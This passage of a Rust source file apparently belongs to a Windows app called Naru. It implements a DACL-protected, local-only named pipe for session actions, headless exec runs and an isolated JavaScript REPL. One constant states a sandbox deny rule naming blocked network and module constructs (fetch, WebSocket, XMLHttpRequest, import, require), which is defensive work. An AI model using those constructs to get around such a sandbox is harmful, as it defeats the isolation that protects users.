//! A per-profile Windows pipe for session, routine, headless `exec`, and isolated `repl` commands.

use crate::agent_rt::runtime::MAX_MESSAGE_CHARS;
use crate::profile_family::{self, DEFAULT_ID};
use serde::{de::DeserializeOwned, Deserialize, Serialize};
use serde_json::Value;
use sha2::{Digest, Sha256};
use std::{
    ffi::c_void,
    fmt,
    fs::OpenOptions,
    io,
    mem::size_of,
    os::windows::{
        fs::OpenOptionsExt,
        io::{AsRawHandle, FromRawHandle, OwnedHandle},
    },
    panic::{catch_unwind, AssertUnwindSafe},
    path::Path,
    ptr,
    sync::{
        atomic::{AtomicBool, AtomicUsize, Ordering},
        mpsc, Arc, Mutex, MutexGuard,
    },
    thread,
    time::{Duration, Instant},
};
use uuid::{Uuid, Version};
use windows::{
    core::{PCWSTR, PWSTR},
    Win32::{
        Foundation::{
            LocalFree, ERROR_FILE_NOT_FOUND, ERROR_IO_PENDING, ERROR_NO_DATA, ERROR_PIPE_BUSY,
            ERROR_PIPE_CONNECTED, ERROR_PIPE_NOT_CONNECTED, ERROR_SEM_TIMEOUT, HANDLE, HLOCAL,
            WAIT_OBJECT_0, WAIT_TIMEOUT,
        },
        Security::{
            Authorization::{
                ConvertSidToStringSidW, ConvertStringSecurityDescriptorToSecurityDescriptorW,
                GetSecurityInfo, SetSecurityInfo, SDDL_REVISION_1, SE_KERNEL_OBJECT,
            },
            GetAce, GetSecurityDescriptorControl, GetSecurityDescriptorDacl, GetTokenInformation,
            TokenUser, ACL, DACL_SECURITY_INFORMATION, OWNER_SECURITY_INFORMATION,
            PROTECTED_DACL_SECURITY_INFORMATION, PSECURITY_DESCRIPTOR, PSID, SECURITY_ATTRIBUTES,
            SE_DACL_PROTECTED, TOKEN_QUERY, TOKEN_USER,
        },
        Storage::FileSystem::{
            CreateFileW, GetFileInformationByHandle, GetFinalPathNameByHandleW, ReadFile,
            WriteFile, BY_HANDLE_FILE_INFORMATION, FILE_FLAGS_AND_ATTRIBUTES,
            FILE_FLAG_BACKUP_SEMANTICS, FILE_FLAG_FIRST_PIPE_INSTANCE, FILE_FLAG_OVERLAPPED,
            FILE_READ_ATTRIBUTES, FILE_READ_DATA, FILE_SHARE_MODE, FILE_WRITE_DATA, OPEN_EXISTING,
            PIPE_ACCESS_DUPLEX, READ_CONTROL, SECURITY_ANONYMOUS, SECURITY_SQOS_PRESENT,
            SYNCHRONIZE, VOLUME_NAME_NT, WRITE_DAC,
        },
        System::{
            Pipes::{
                ConnectNamedPipe, CreateNamedPipeW, DisconnectNamedPipe,
                GetNamedPipeServerProcessId, WaitNamedPipeW, PIPE_READMODE_BYTE,
                PIPE_REJECT_REMOTE_CLIENTS, PIPE_TYPE_BYTE, PIPE_WAIT,
            },
            Threading::{
                CreateEventW, GetCurrentProcess, OpenProcess, OpenProcessToken, SetEvent,
                WaitForMultipleObjects, WaitForSingleObject, INFINITE,
                PROCESS_QUERY_LIMITED_INFORMATION, PROCESS_SYNCHRONIZE,
            },
            IO::{CancelIoEx, GetOverlappedResult, OVERLAPPED},
        },
    },
};

// serde_json emits UTF-8 for Unicode and can use six bytes for a control
// character. Allow another 128 bytes for the verb, ID, fields and newline.
const REQUEST_LIMIT: usize = MAX_MESSAGE_CHARS * 6 + 128;
// Extended developer actions (`exec_start`, `repl_eval`) carry metadata beside the prompt/script.
const DEV_REQUEST_LIMIT: usize = MAX_MESSAGE_CHARS * 6 + 2048;
const REPLY_LIMIT: usize = 4 * 1024;
/// Maximum wire reply bytes for developer `exec_poll` and `repl_eval` responses (4 MiB).
pub const DEV_REPLY_LIMIT: usize = 4 * 1024 * 1024;
/// Maximum UTF-8 byte length of an isolated JS REPL script sent over the pipe (256 KiB).
pub const MAX_REPL_SCRIPT_BYTES: usize = 256 * 1024;
/// Minimum isolated JS REPL execution timeout in milliseconds (1 second).
pub const MIN_REPL_TIMEOUT_MS: u64 = 1_000;
/// Maximum isolated JS REPL execution timeout in milliseconds (120 seconds).
pub const MAX_REPL_TIMEOUT_MS: u64 = 120_000;
const MAX_IDENTIFIER_LEN: usize = 128;
const PIPE_READ_CHUNK: usize = 16 * 1024;
const CONNECTION_WAIT: Duration = Duration::from_secs(1);
const STARTUP_WAIT: Duration = Duration::from_secs(20);
const STARTUP_RETRY: Duration = Duration::from_millis(100);
const REQUEST_WAIT: Duration = Duration::from_secs(2);
const HANDLER_WAIT: Duration = Duration::from_secs(5);
const RESPONSE_WAIT: Duration = Duration::from_secs(8);
/// A cold session send may first need to read the saved provider account status.
pub const SESSION_MESSAGE_STATUS_WAIT: Duration = Duration::from_secs(8);
const ACK_WAIT: Duration = Duration::from_secs(1);
const CANCEL_POLL_SLICE: Duration = Duration::from_millis(40);
const DEV_PIPE_WORKERS: usize = 4;
// FILE_GENERIC_WRITE would also grant FILE_CREATE_PIPE_INSTANCE.
const CLIENT_ACCESS: u32 =
    FILE_READ_DATA.0 | FILE_WRITE_DATA.0 | FILE_READ_ATTRIBUTES.0 | READ_CONTROL.0 | SYNCHRONIZE.0;
const NOT_RUNNING: &str = "이 프로필에서 중단 요청을 받을 나루가 실행 중이지 않습니다.";
const BUSY: &str = "나루가 다른 프로필 제어 요청을 처리 중입니다.";
const BAD_REQUEST: &str = "프로필 제어 요청 형식이 올바르지 않습니다.";
const BAD_QUEUE_TEXT: &str = "대기 메시지 본문이 비어 있거나 글자 수 상한을 넘었습니다.";
const BAD_MESSAGE_TEXT: &str = "메시지 본문이 비어 있거나 글자 수 상한을 넘었습니다.";
const BAD_REPL_SCRIPT: &str = "REPL 스크립트가 비어 있거나 크기 상한(256KiB)을 넘었습니다.";
const UNVERIFIED: &str = "이 프로필의 나루 제어 연결을 확인할 수 없습니다.";
const UNWIRED_DEV_ACTION: &str =
    "현재 실행 중인 나루 호스트에 확장 CLI 실행/REPL 처리기가 연결되어 있지 않습니다.";

/// Canonical message returned when no running Naru host owns the profile pipe.
pub const NOT_RUNNING_MESSAGE: &str = NOT_RUNNING;
/// Canonical message returned when the profile pipe is temporarily saturated.
pub const BUSY_MESSAGE: &str = BUSY;
/// Canonical message returned when a client operation is interrupted via `cancel_flag`.
pub const CANCELLED_MESSAGE: &str = "사용자 요청으로 프로필 제어 작업이 취소되었습니다.";
/// Canonical D-3 policy rejection message for forbidden network/module constructs in isolated REPL.
pub const D3_REPL_POLICY_DENIED: &str =
    "D-3 격리 REPL에서는 외부 네트워크 및 모듈 로드(fetch, WebSocket, XMLHttpRequest, import, require)가 차단됩니다.";

#[derive(Clone, Eq, PartialEq)]
pub enum ControlAction {
    Stop,
    Archive,
    Restore,
    Delete,
    SendMessage {
        text: String,
    },
    QueueEdit {
        timestamp: i64,
        text: String,
    },
    QueueRemove {
        timestamp: i64,
    },
    QueueSendNow {
        timestamp: i64,
    },
    QueueMove {
        timestamp: i64,
        before_timestamp: Option<i64>,
    },
    RoutinePause,
    RoutineResume,
}

impl fmt::Debug for ControlAction {
    fn fmt(&self, formatter: &mut fmt::Formatter<'_>) -> fmt::Result {
        // Never include message text in diagnostic output.
        formatter.write_str(self.verb())
    }
}

impl ControlAction {
    fn preparation_budget(&self) -> Duration {
        if matches!(self, Self::SendMessage { .. }) {
            SESSION_MESSAGE_STATUS_WAIT
        } else {
            Duration::ZERO
        }
    }

    fn verb(&self) -> &'static str {
        match self {
            Self::Stop => "stop",
            Self::Archive => "archive",
            Self::Restore => "restore",
            Self::Delete => "delete",
            Self::SendMessage { .. } => "send_message",
            Self::QueueEdit { .. } => "queue_edit",
            Self::QueueRemove { .. } => "queue_remove",
            Self::QueueSendNow { .. } => "queue_send_now",
            Self::QueueMove { .. } => "queue_move",
            Self::RoutinePause => "routine_pause",
            Self::RoutineResume => "routine_resume",
        }
    }

    fn unknown(&self) -> &'static str {
        match self {
            Self::Stop => {
                "중단 요청의 결과를 확인하지 못했습니다. 나루에서 대화 상태를 확인하세요."
            }
            Self::Archive => {
                "보관 요청의 결과를 확인하지 못했습니다. 나루에서 대화 상태를 확인하세요."
            }
            Self::Restore => {
                "복원 요청의 결과를 확인하지 못했습니다. 나루에서 대화 상태를 확인하세요."
            }
            Self::Delete => {
                "삭제 요청의 결과를 확인하지 못했습니다. 나루에서 대화 상태를 확인하세요."
            }
            Self::SendMessage { .. } => {
                "메시지 전송 요청의 결과를 확인하지 못했습니다. 나루에서 대화 상태를 확인하세요."
            }
            Self::QueueEdit { .. } => {
                "대기 메시지 수정 결과를 확인하지 못했습니다. 나루에서 대기열을 확인하세요."
            }
            Self::QueueRemove { .. } => {
                "대기 메시지 취소 결과를 확인하지 못했습니다. 나루에서 대기열을 확인하세요."
            }
            Self::QueueSendNow { .. } => {
                "대기 메시지 즉시 전송 결과를 확인하지 못했습니다. 나루에서 대화를 확인하세요."
            }
            Self::QueueMove { .. } => {
                "대기 메시지 순서 변경 결과를 확인하지 못했습니다. 나루에서 대기열을 확인하세요."
            }
            Self::RoutinePause => {
                "루틴 일시 정지 결과를 확인하지 못했습니다. 나루에서 루틴을 확인하세요."
            }
            Self::RoutineResume => {
                "루틴 다시 시작 결과를 확인하지 못했습니다. 나루에서 루틴을 확인하세요."
            }
        }
    }
}

/// Developer CLI (`exec` and `repl`) commands carried over the DACL-protected profile pipe.
#[derive(Clone, Eq, PartialEq)]
pub enum PipeCommand {
    ExecStart {
        source: crate::ai_workspace::ExecSource,
        session_id: Option<String>,
        project_id: Option<String>,
        provider: Option<String>,
        model: Option<String>,
        prompt: String,
        permission_mode: String,
    },
    ExecCancel {
        run_id: Option<String>,
    },
    ExecPoll {
        run_id: String,
        after_seq: u64,
    },
    ReplEval {
        profile_id: String,
        binding_id: Option<String>,
        script: String,
        timeout_ms: u64,
        reset_context: bool,
    },
    ReplReset {
        profile_id: String,
        binding_id: Option<String>,
    },
}

pub type DevControlAction = PipeCommand;

impl fmt::Debug for PipeCommand {
    fn fmt(&self, formatter: &mut fmt::Formatter<'_>) -> fmt::Result {
        // Never include prompt or script payloads in diagnostic output.
        formatter.write_str(self.verb())
    }
}

impl PipeCommand {
    pub fn verb(&self) -> &'static str {
        match self {
            Self::ExecStart { .. } => "exec_start",
            Self::ExecCancel { .. } => "exec_cancel",
            Self::ExecPoll { .. } => "exec_poll",
            Self::ReplEval { .. } => "repl_eval",
            Self::ReplReset { .. } => "repl_reset",
        }
    }

    fn handler_budget(&self) -> Duration {
        match self {
            Self::ExecStart { .. } => SESSION_MESSAGE_STATUS_WAIT,
            Self::ReplEval { timeout_ms, .. } => Duration::from_millis(*timeout_ms),
            Self::ExecCancel { .. } | Self::ExecPoll { .. } | Self::ReplReset { .. } => {
                Duration::ZERO
            }
        }
    }

    fn unknown(&self) -> &'static str {
        match self {
            Self::ExecStart { .. } => "독립 실행 시작 요청의 결과를 확인하지 못했습니다.",
            Self::ExecCancel { .. } => "독립 실행 취소 요청의 결과를 확인하지 못했습니다.",
            Self::ExecPoll { .. } => "독립 실행 스트림 조회 결과를 확인하지 못했습니다.",
            Self::ReplEval { .. } => "격리 REPL 실행 결과를 확인하지 못했습니다.",
            Self::ReplReset { .. } => "격리 REPL 초기화 결과를 확인하지 못했습니다.",
        }
    }
}

#[derive(Clone, Debug, PartialEq, Eq, Serialize, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct ExecStartReply {
    pub session_id: String,
    pub run_id: String,
    pub turn_id: String,
    pub resumed: bool,
}

#[derive(Clone, Debug, PartialEq, Serialize, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct ExecPollReply {
    pub events: Vec<Value>,
    pub done: bool,
}

#[derive(Clone, Debug, PartialEq, Serialize, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct ReplEvalReply {
    pub ok: bool,
    pub binding_id: String,
    pub profile_id: String,
    pub context_reset: bool,
    pub stdout: String,
    pub value: Option<Value>,
    pub artifacts: Vec<String>,
    pub error: Option<String>,
    pub timed_out: bool,
}

#[derive(Clone, Debug, PartialEq, Eq, Serialize, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct ReplResetReply {
    pub binding_id: Option<String>,
    pub profile_id: String,
    pub context_reset: bool,
}

#[derive(Clone, Debug, PartialEq)]
pub enum PipeReply {
    ExecStarted(ExecStartReply),
    ExecCancelled,
    ExecPolled(ExecPollReply),
    ReplEvaluated(ReplEvalReply),
    ReplResetDone(ReplResetReply),
}

#[derive(Clone, Debug, PartialEq, Eq)]
pub enum PipeRequestError {
    Timeout,
    Cancelled,
    Disconnected(String),
    Rejected(String),
    Protocol(String),
}

impl fmt::Display for PipeRequestError {
    fn fmt(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result {
        match self {
            Self::Timeout => f.write_str("제한 시간 안에 프로필 파이프 응답을 받지 못했습니다."),
            Self::Cancelled => f.write_str(CANCELLED_MESSAGE),
            Self::Disconnected(msg) | Self::Rejected(msg) | Self::Protocol(msg) => f.write_str(msg),
        }
    }
}

#[derive(Clone, Debug, PartialEq, Eq)]
pub struct PipeDaclAudit {
    pub owner_sid: String,
    pub dacl_protected: bool,
    pub allowed_sids: Vec<String>,
    pub unexpected_aces: usize,
}

pub struct ControlServer {
    shutdown: Arc<OwnedHandle>,
}

impl Drop for ControlServer {
    fn drop(&mut self) {
        // The listener can cancel its current overlapped operation. A handler
        // already dispatched to the host cannot delay shutdown of the listener.
        unsafe {
            let _ = SetEvent(raw(&self.shutdown));
        }
    }
}

struct HandlerPair<H, D> {
    legacy: H,
    dev: Option<D>,
}

struct DevSharedHandlers<H, D> {
    legacy: H,
    dev: D,
    active_repl_evals: AtomicUsize,
}

pub fn serve(
    profile: &Path,
    handler: impl Fn(ControlAction, &str) -> Result<(), String> + Send + 'static,
) -> Result<ControlServer, String> {
    let endpoint = Endpoint::of(profile)?;
    let pipe = endpoint
        .listen()
        .map_err(|error| format!("나루 프로필 제어 수신기를 시작할 수 없습니다. {error}"))?;
    let shutdown = Arc::new(event().map_err(|error| error.to_string())?);
    let listener_shutdown = Arc::clone(&shutdown);
    let handlers = HandlerPair {
        legacy: handler,
        dev: None::<fn(PipeCommand, &str) -> Result<PipeReply, String>>,
    };
    thread::Builder::new()
        .name("naru-profile-control".into())
        .spawn(move || listen(pipe, listener_shutdown, handlers))
        .map_err(|error| format!("나루 프로필 제어 수신기를 시작할 수 없습니다. {error}"))?;
    Ok(ControlServer { shutdown })
}

pub fn serve_with_dev(
    profile: &Path,
    handler: impl Fn(ControlAction, &str) -> Result<(), String> + Send + Sync + 'static,
    dev_handler: impl Fn(PipeCommand, &str) -> Result<PipeReply, String> + Send + Sync + 'static,
) -> Result<ControlServer, String> {
    let endpoint = Endpoint::of(profile)?;
    let pipes = endpoint
        .listen_pool(DEV_PIPE_WORKERS)
        .map_err(|error| format!("나루 프로필 제어 수신기를 시작할 수 없습니다. {error}"))?;
    let shutdown = Arc::new(event().map_err(|error| error.to_string())?);
    let shared = Arc::new(DevSharedHandlers {
        legacy: handler,
        dev: dev_handler,
        active_repl_evals: AtomicUsize::new(0),
    });
    for (idx, pipe) in pipes.into_iter().enumerate() {
        let worker_shutdown = Arc::clone(&shutdown);
        let worker_shared = Arc::clone(&shared);
        thread::Builder::new()
            .name(format!("naru-profile-control-dev-{idx}"))
            .spawn(move || listen_dev_worker(pipe, worker_shutdown, worker_shared))
            .map_err(|error| format!("나루 프로필 제어 수신기를 시작할 수 없습니다. {error}"))?;
    }
    Ok(ControlServer { shutdown })
}

pub fn request_stop(profile: &Path, id: &str) -> Result<(), String> {
    let action = ControlAction::Stop;
    let frame = encode_request(&action, id)?;
    let endpoint = Endpoint::of(profile)?;
    let pipe = endpoint
        .connect(Instant::now() + CONNECTION_WAIT)
        .map_err(|error| error.message(&action))?;
    send_request(&endpoint, pipe, &action, &frame)
}

pub fn request_archive(
    profile: &Path,
    id: &str,
    archived: bool,
    start: impl FnOnce() -> Result<(), String>,
) -> Result<(), String> {
    let action = if archived {
        ControlAction::Archive
    } else {
        ControlAction::Restore
    };
    request_with_start(profile, id, action, start)
}

pub fn request_routine_pause(
    profile: &Path,
    id: &str,
    paused: bool,
    start: impl FnOnce() -> Result<(), String>,
) -> Result<(), String> {
    let action = if paused {
        ControlAction::RoutinePause
    } else {
        ControlAction::RoutineResume
    };
    request_with_start(profile, id, action, start)
}

pub fn request_delete(
    profile: &Path,
    id: &str,
    start: impl FnOnce() -> Result<(), String>,
) -> Result<(), String> {
    request_with_start(profile, id, ControlAction::Delete, start)
}

pub fn request_send_message(
    profile: &Path,
    id: &str,
    text: &str,
    start: impl FnOnce() -> Result<(), String>,
) -> Result<(), String> {
    if !valid_message_text(text) {
        return Err(BAD_MESSAGE_TEXT.into());
    }
    request_with_start(
        profile,
        id,
        ControlAction::SendMessage { text: text.into() },
        start,
    )
}

pub fn request_queue_edit(
    profile: &Path,
    id: &str,
    timestamp: i64,
    text: &str,
    start: impl FnOnce() -> Result<(), String>,
) -> Result<(), String> {
    if !valid_message_text(text) {
        return Err(BAD_QUEUE_TEXT.into());
    }
    request_with_start(
        profile,
        id,
        ControlAction::QueueEdit {
            timestamp,
            text: text.into(),
        },
        start,
    )
}

pub fn request_queue_remove(
    profile: &Path,
    id: &str,
    timestamp: i64,
    start: impl FnOnce() -> Result<(), String>,
) -> Result<(), String> {
    request_with_start(profile, id, ControlAction::QueueRemove { timestamp }, start)
}

pub fn request_queue_send_now(
    profile: &Path,
    id: &str,
    timestamp: i64,
    start: impl FnOnce() -> Result<(), String>,
) -> Result<(), String> {
    request_with_start(
        profile,
        id,
        ControlAction::QueueSendNow { timestamp },
        start,
    )
}

pub fn request_queue_move(
    profile: &Path,
    id: &str,
    timestamp: i64,
    before_timestamp: Option<i64>,
    start: impl FnOnce() -> Result<(), String>,
) -> Result<(), String> {
    request_with_start(
        profile,
        id,
        ControlAction::QueueMove {
            timestamp,
            before_timestamp,
        },
        start,
    )
}

pub fn request_exec_start(
    profile: &Path,
    target_id: &str,
    command: PipeCommand,
    start: impl FnOnce() -> Result<(), String>,
) -> Result<ExecStartReply, String> {
    let deadline = Instant::now() + STARTUP_WAIT + RESPONSE_WAIT + command.handler_budget();
    request_exec_start_with_deadline(profile, target_id, command, deadline, None, start)
        .map_err(|error| error.to_string())
}

pub fn request_exec_start_with_deadline(
    profile: &Path,
    target_id: &str,
    command: PipeCommand,
    deadline: Instant,
    cancel: Option<&AtomicBool>,
    start: impl FnOnce() -> Result<(), String>,
) -> Result<ExecStartReply, PipeRequestError> {
    if cancel.is_some_and(|c| c.load(Ordering::Acquire)) {
        return Err(PipeRequestError::Cancelled);
    }
    if let PipeCommand::ExecStart { prompt, .. } = &command {
        if !valid_message_text(prompt) {
            return Err(PipeRequestError::Rejected(BAD_MESSAGE_TEXT.into()));
        }
    } else {
        return Err(PipeRequestError::Protocol(BAD_REQUEST.into()));
    }
    let frame = encode_pipe_command(&command, target_id).map_err(PipeRequestError::Protocol)?;
    let endpoint = Endpoint::of(profile).map_err(PipeRequestError::Disconnected)?;
    let now = Instant::now();
    if deadline <= now {
        return Err(PipeRequestError::Timeout);
    }
    let connect_deadline = deadline.min(now + CONNECTION_WAIT);
    let pipe = match endpoint.connect_cancellable(connect_deadline, cancel) {
        Ok(pipe) => pipe,
        Err(ConnectionError::Cancelled) => return Err(PipeRequestError::Cancelled),
        Err(ConnectionError::Missing) => {
            start().map_err(PipeRequestError::Disconnected)?;
            let startup_cap = Instant::now() + STARTUP_WAIT;
            endpoint.wait_for_dev_startup_until(deadline.min(startup_cap), cancel)?
        }
        Err(ConnectionError::Busy) if Instant::now() >= deadline => {
            return Err(PipeRequestError::Timeout);
        }
        Err(error) => {
            return Err(PipeRequestError::Disconnected(
                error.dev_message(&command).into(),
            ));
        }
    };
    let rpc_cap = Instant::now() + RESPONSE_WAIT + command.handler_budget();
    let rpc_deadline = deadline.min(rpc_cap);
    if rpc_deadline <= Instant::now() {
        return Err(PipeRequestError::Timeout);
    }
    match send_pipe_command(&endpoint, pipe, &command, &frame, rpc_deadline, cancel)? {
        PipeReply::ExecStarted(reply) => Ok(reply),
        _ => Err(PipeRequestError::Protocol(command.unknown().into())),
    }
}

pub fn request_exec_poll(
    profile: &Path,
    session_id: &str,
    run_id: &str,
    after_seq: u64,
    deadline: Instant,
) -> Result<ExecPollReply, PipeRequestError> {
    request_exec_poll_interruptible(profile, session_id, run_id, after_seq, deadline, None)
}

pub fn request_exec_poll_interruptible(
    profile: &Path,
    session_id: &str,
    run_id: &str,
    after_seq: u64,
    deadline: Instant,
    cancel: Option<&AtomicBool>,
) -> Result<ExecPollReply, PipeRequestError> {
    if cancel.is_some_and(|c| c.load(Ordering::Acquire)) {
        return Err(PipeRequestError::Cancelled);
    }
    let command = PipeCommand::ExecPoll {
        run_id: run_id.to_owned(),
        after_seq,
    };
    let frame = encode_pipe_command(&command, session_id).map_err(PipeRequestError::Protocol)?;
    let endpoint = Endpoint::of(profile).map_err(PipeRequestError::Disconnected)?;
    let now = Instant::now();
    if deadline <= now {
        return Err(PipeRequestError::Timeout);
    }
    let connect_deadline = deadline.min(now + CONNECTION_WAIT);
    let pipe = match endpoint.connect_cancellable(connect_deadline, cancel) {
        Ok(pipe) => pipe,
        Err(ConnectionError::Cancelled) => return Err(PipeRequestError::Cancelled),
        Err(ConnectionError::Busy) if Instant::now() >= deadline => {
            return Err(PipeRequestError::Timeout);
        }
        Err(ConnectionError::Busy) => {
            return Err(PipeRequestError::Rejected(BUSY.into()));
        }
        Err(error) => {
            return Err(PipeRequestError::Disconnected(
                error.dev_message(&command).into(),
            ));
        }
    };
    let rpc_deadline = deadline.min(Instant::now() + RESPONSE_WAIT);
    match send_pipe_command(&endpoint, pipe, &command, &frame, rpc_deadline, cancel)? {
        PipeReply::ExecPolled(reply) => Ok(reply),
        _ => Err(PipeRequestError::Protocol(command.unknown().into())),
    }
}

pub fn request_exec_cancel(
    profile: &Path,
    session_id: &str,
    run_id: Option<&str>,
) -> Result<(), String> {
    let command = PipeCommand::ExecCancel {
        run_id: run_id.map(str::to_owned),
    };
    let frame = encode_pipe_command(&command, session_id)?;
    let endpoint = Endpoint::of(profile)?;
    let pipe = endpoint
        .connect(Instant::now() + CONNECTION_WAIT)
        .map_err(|error| error.dev_message(&command).to_owned())?;
    let deadline = Instant::now() + RESPONSE_WAIT;
    match send_pipe_command(&endpoint, pipe, &command, &frame, deadline, None) {
        Ok(PipeReply::ExecCancelled) => Ok(()),
        Ok(_) => Err(command.unknown().into()),
        Err(error) => Err(error.to_string()),
    }
}

pub fn request_repl_eval(
    profile: &Path,
    target_id: &str,
    command: PipeCommand,
    start: impl FnOnce() -> Result<(), String>,
) -> Result<ReplEvalReply, String> {
    request_repl_eval_interruptible(profile, target_id, command, None, start)
        .map_err(|error| error.to_string())
}

pub fn request_repl_eval_interruptible(
    profile: &Path,
    target_id: &str,
    command: PipeCommand,
    cancel: Option<&AtomicBool>,
    start: impl FnOnce() -> Result<(), String>,
) -> Result<ReplEvalReply, PipeRequestError> {
    if cancel.is_some_and(|c| c.load(Ordering::Acquire)) {
        return Err(PipeRequestError::Cancelled);
    }
    let (effective_profile, effective_binding, timeout_ms) = match &command {
        PipeCommand::ReplEval {
            profile_id,
            binding_id,
            script,
            timeout_ms,
            ..
        } => {
            if let Err(msg) = check_d3_isolated_script_policy(script) {
                return Err(PipeRequestError::Rejected(msg.to_owned()));
            }
            (
                profile_id.clone(),
                binding_id
                    .clone()
                    .unwrap_or_else(|| target_id.to_owned()),
                *timeout_ms,
            )
        }
        _ => return Err(PipeRequestError::Protocol(BAD_REQUEST.into())),
    };
    let frame = encode_pipe_command(&command, target_id).map_err(PipeRequestError::Protocol)?;
    let endpoint = Endpoint::of(profile).map_err(PipeRequestError::Disconnected)?;
    let pipe = match endpoint.connect_cancellable(Instant::now() + CONNECTION_WAIT, cancel) {
        Ok(pipe) => pipe,
        Err(ConnectionError::Cancelled) => return Err(PipeRequestError::Cancelled),
        Err(ConnectionError::Missing) => {
            start().map_err(PipeRequestError::Disconnected)?;
            endpoint.wait_for_dev_startup_until(Instant::now() + STARTUP_WAIT, cancel)?
        }
        Err(error) => {
            return Err(PipeRequestError::Disconnected(
                error.dev_message(&command).into(),
            ));
        }
    };
    let deadline = Instant::now() + Duration::from_millis(timeout_ms) + RESPONSE_WAIT;
    match send_pipe_command(&endpoint, pipe, &command, &frame, deadline, cancel) {
        Ok(PipeReply::ReplEvaluated(reply)) => Ok(reply),
        Ok(_) => Err(PipeRequestError::Protocol(command.unknown().into())),
        Err(PipeRequestError::Timeout) => Ok(ReplEvalReply {
            ok: false,
            binding_id: effective_binding,
            profile_id: effective_profile,
            context_reset: true,
            stdout: String::new(),
            value: None,
            artifacts: Vec::new(),
            error: Some("격리 REPL 실행이 제한 시간(최대 120초)을 초과해 중단되었습니다.".into()),
            timed_out: true,
        }),
        Err(error) => Err(error),
    }
}

pub fn request_repl_reset(
    profile: &Path,
    target_id: &str,
    profile_id: &str,
    binding_id: Option<&str>,
) -> Result<ReplResetReply, String> {
    let command = PipeCommand::ReplReset {
        profile_id: profile_id.to_owned(),
        binding_id: binding_id.map(str::to_owned),
    };
    let frame = encode_pipe_command(&command, target_id)?;
    let endpoint = Endpoint::of(profile)?;
    let pipe = endpoint
        .connect(Instant::now() + CONNECTION_WAIT)
        .map_err(|error| error.dev_message(&command).to_owned())?;
    let deadline = Instant::now() + RESPONSE_WAIT;
    match send_pipe_command(&endpoint, pipe, &command, &frame, deadline, None) {
        Ok(PipeReply::ReplResetDone(reply)) => Ok(reply),
        Ok(_) => Err(command.unknown().into()),
        Err(error) => Err(error.to_string()),
    }
}

fn request_with_start(
    profile: &Path,
    id: &str,
    action: ControlAction,
    start: impl FnOnce() -> Result<(), String>,
) -> Result<(), String> {
    let frame = encode_request(&action, id)?;
    let endpoint = Endpoint::of(profile)?;
    let pipe = match endpoint.connect(Instant::now() + CONNECTION_WAIT) {
        Ok(pipe) => pipe,
        Err(ConnectionError::Missing) => {
            start()?;
            endpoint.wait_for_startup(&action)?
        }
        Err(error) => return Err(error.message(&action).into()),
    };
    send_request(&endpoint, pipe, &action, &frame)
}

fn send_request(
    endpoint: &Endpoint,
    pipe: OwnedHandle,
    action: &ControlAction,
    frame: &[u8],
) -> Result<(), String> {
    let _server_process =
        authenticate_server(raw(&pipe), &endpoint.sid).map_err(|_| UNVERIFIED.to_owned())?;
    let deadline = Instant::now() + RESPONSE_WAIT + action.preparation_budget();
    // After the first write attempt the host may have handled the request, even
    // if its response is lost. Nothing here resends the command.
    write_all(raw(&pipe), None, deadline, frame).map_err(|_| action.unknown().to_owned())?;
    let response = read_line(raw(&pipe), None, deadline, REPLY_LIMIT)
        .map_err(|_| action.unknown().to_owned())?;
    let response =
        serde_json::from_slice::<Reply>(&response).map_err(|_| action.unknown().to_owned())?;
    // Closing the client handle acknowledges that the reply has been read.
    response.confirm(action)
}

fn send_pipe_command(
    endpoint: &Endpoint,
    pipe: OwnedHandle,
    command: &PipeCommand,
    frame: &[u8],
    deadline: Instant,
    cancel: Option<&AtomicBool>,
) -> Result<PipeReply, PipeRequestError> {
    let _server_process = authenticate_server(raw(&pipe), &endpoint.sid)
        .map_err(|_| PipeRequestError::Disconnected(UNVERIFIED.to_owned()))?;
    write_all_cancellable(raw(&pipe), None, deadline, cancel, frame).map_err(|error| {
        match error.kind() {
            io::ErrorKind::Interrupted => PipeRequestError::Cancelled,
            io::ErrorKind::TimedOut => PipeRequestError::Timeout,
            _ => PipeRequestError::Disconnected("프로필 제어 파이프 연결이 끊어졌습니다.".into()),
        }
    })?;
    let response = read_line_cancellable(raw(&pipe), None, deadline, cancel, DEV_REPLY_LIMIT)
        .map_err(|error| match error.kind() {
            io::ErrorKind::Interrupted => PipeRequestError::Cancelled,
            io::ErrorKind::TimedOut => PipeRequestError::Timeout,
            io::ErrorKind::UnexpectedEof | io::ErrorKind::BrokenPipe => PipeRequestError::Disconnected(
                "응답 수신 전 나루 호스트 파이프 연결이 끊어졌습니다.".into(),
            ),
            _ => PipeRequestError::Protocol(command.unknown().into()),
        })?;
    let reply = serde_json::from_slice::<Reply>(&response)
        .map_err(|_| PipeRequestError::Protocol(command.unknown().into()))?;
    reply.confirm_dev(command)
}

fn valid_uuid_v4(id: &str) -> bool {
    Uuid::parse_str(id).is_ok_and(|uuid| {
        uuid.get_version() == Some(Version::Random) && uuid.hyphenated().to_string() == id
    })
}

fn valid_target_id(verb: &str, id: &str) -> bool {
    if matches!(verb, "routine_pause" | "routine_resume") {
        return crate::routines::valid_id(id);
    }
    valid_uuid_v4(id)
}

fn valid_profile_id(id: &str) -> bool {
    id == DEFAULT_ID || profile_family::valid_id(id)
}

fn valid_permission_mode(mode: &str) -> bool {
    // Headless CLI `exec` fails closed on anything above `guard` (no `full-access` escalation).
    matches!(mode, "read-only" | "guard")
}

fn valid_exec_provider(provider: &str) -> bool {
    matches!(provider, "openai-codex" | "claude-code")
}

fn valid_identifier(value: &str) -> bool {
    !value.is_empty()
        && value.len() <= MAX_IDENTIFIER_LEN
        && value
            .bytes()
            .all(|b| b.is_ascii_alphanumeric() || matches!(b, b'-' | b'_' | b'.' | b':'))
}

fn valid_message_text(text: &str) -> bool {
    text.chars().take(MAX_MESSAGE_CHARS + 1).count() <= MAX_MESSAGE_CHARS && !text.trim().is_empty()
}

fn valid_repl_script(script: &str) -> bool {
    !script.trim().is_empty() && script.len() <= MAX_REPL_SCRIPT_BYTES && !script.contains('\0')
}

fn valid_repl_timeout(timeout_ms: u64) -> bool {
    (MIN_REPL_TIMEOUT_MS..=MAX_REPL_TIMEOUT_MS).contains(&timeout_ms)
}

/// Client-and-pipe fail-closed preflight defense-in-depth layer for D-3 isolated REPL scripts.
///
/// Primary D-3 security boundary: the CEF host's 5-layer isolated `RequestContext`
